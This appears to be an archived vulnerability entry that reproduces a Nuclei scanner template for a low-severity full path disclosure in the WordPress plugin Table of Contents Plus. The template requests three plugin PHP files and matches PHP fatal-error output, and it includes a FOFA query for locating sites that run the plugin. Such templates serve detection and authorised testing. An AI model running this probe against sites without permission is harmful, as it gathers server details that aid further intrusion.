---
title: 'wp-toc-plus-fpd: WordPress Plugin Table of Contents Plus - Full Path Disclosure'
cve: ''
severity: 低危
type: ''
vendor: michael
product: WordPress Plugin Table of Contents Plus
published: '2026-01-08'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-toc-plus-fpd.yaml
biupoc_url: https://poc.biu.life/ti/y_CfkcL1WfkEuiIxWThrUZMfwZ01ax8vH-y5gcJcNUQUeEFjv4UadCpsdQwtk2kXoWCojIflA3X50je_3PaOM6zuCT3F1e9lP1sakRVRRKoxDnibTGmXNlLvHSzTmRhiLyk
references:
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-toc-plus-fpd.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-table-of-contents-plus-fpd.yaml
- https://pentest-tools.com/vulnerabilities-exploits/wordpress-plugin-table-of-contents-plus-full-path-disclosure_28376
- https://pentest-tools.com/vulnerabilities-exploits/wordpress-table-of-contents-plus-full-path-disclosure_28401
- https://wpscan.com/plugin/table-of-contents-plus/
- https://s4e.io/tools/wordpress-plugin-table-of-contents-plus-full-path-disclosure-scanner
---

# wp-toc-plus-fpd: WordPress Plugin Table of Contents Plus - Full Path Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/y_CfkcL1WfkEuiIxWThrUZMfwZ01ax8vH-y5gcJcNUQUeEFjv4UadCpsdQwtk2kXoWCojIflA3X50je_3PaOM6zuCT3F1e9lP1sakRVRRKoxDnibTGmXNlLvHSzTmRhiLyk) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：WordPress Plugin Table of Contents Plus
- **收录日期**：2026-01-08
- **PoC 状态**：Public

## 描述

The Table of Contents Plus WordPress plugin is vulnerable to Full Path Disclosure. This vulnerability allows attackers to view the full server path by accessing certain files or triggering error conditions, which can aid in further attacks such as directory traversal or local file inclusion.

## PoC

```yaml
id: wp-toc-plus-fpd

info:
  name: WordPress Plugin Table of Contents Plus - Full Path Disclosure
  author: ritikchaddha
  severity: low
  description: |
    The Table of Contents Plus WordPress plugin is vulnerable to Full Path Disclosure. This vulnerability allows attackers to view the full server path by accessing certain files or triggering error conditions, which can aid in further attacks such as directory traversal or local file inclusion.
  impact: |
    An attacker can exploit this vulnerability to gain insights into the server's directory structure, which can be leveraged to perform further attacks such as directory traversal or local file inclusion.
  remediation: |
    Update the Table of Contents Plus plugin to the latest version. Ensure error reporting is disabled in production environments and implement proper error handling that doesn't expose full paths.
  reference:
    - https://wordpress.org/plugins/table-of-contents-plus/
    - https://wpscan.com/plugins/table-of-contents-plus/
  metadata:
    verified: true
    max-request: 3
    vendor: michael
    product: table-of-contents-plus
    fofa-query: body="wp-content/plugins/table-of-contents-plus"
  tags: wp,wordpress,wp-plugin,table-of-contents-plus,fpd,exposure,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/wp-content/plugins/table-of-contents-plus/toc-plus.php"
      - "{{BaseURL}}/wp-content/plugins/table-of-contents-plus/toc.php"
      - "{{BaseURL}}/wp-content/plugins/table-of-contents-plus/includes/class-toc.php"

    stop-at-first-match: true

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains_all(body, "Fatal error", "undefined function", "table-of-contents-plus")'
        condition: and
# digest: 4a0a00473045022100d18ee9a060605f33c3f27974744f654ddd729c091461b5b7ee9dbcef8e7ba15202207107f3160604340735e5414a6c2a9738fe2dd95afb2432fc545eda7b13052e02:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_wp-toc-plus-fpd-wordpress-plugin-table-of-contents-plus-full-path-disclosure.yaml`](../../pocs/2026/2026_wp-toc-plus-fpd-wordpress-plugin-table-of-contents-plus-full-path-disclosure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-toc-plus-fpd.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-toc-plus-fpd.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-table-of-contents-plus-fpd.yaml
- https://pentest-tools.com/vulnerabilities-exploits/wordpress-plugin-table-of-contents-plus-full-path-disclosure_28376
- https://pentest-tools.com/vulnerabilities-exploits/wordpress-table-of-contents-plus-full-path-disclosure_28401
- https://wpscan.com/plugin/table-of-contents-plus/
- https://s4e.io/tools/wordpress-plugin-table-of-contents-plus-full-path-disclosure-scanner
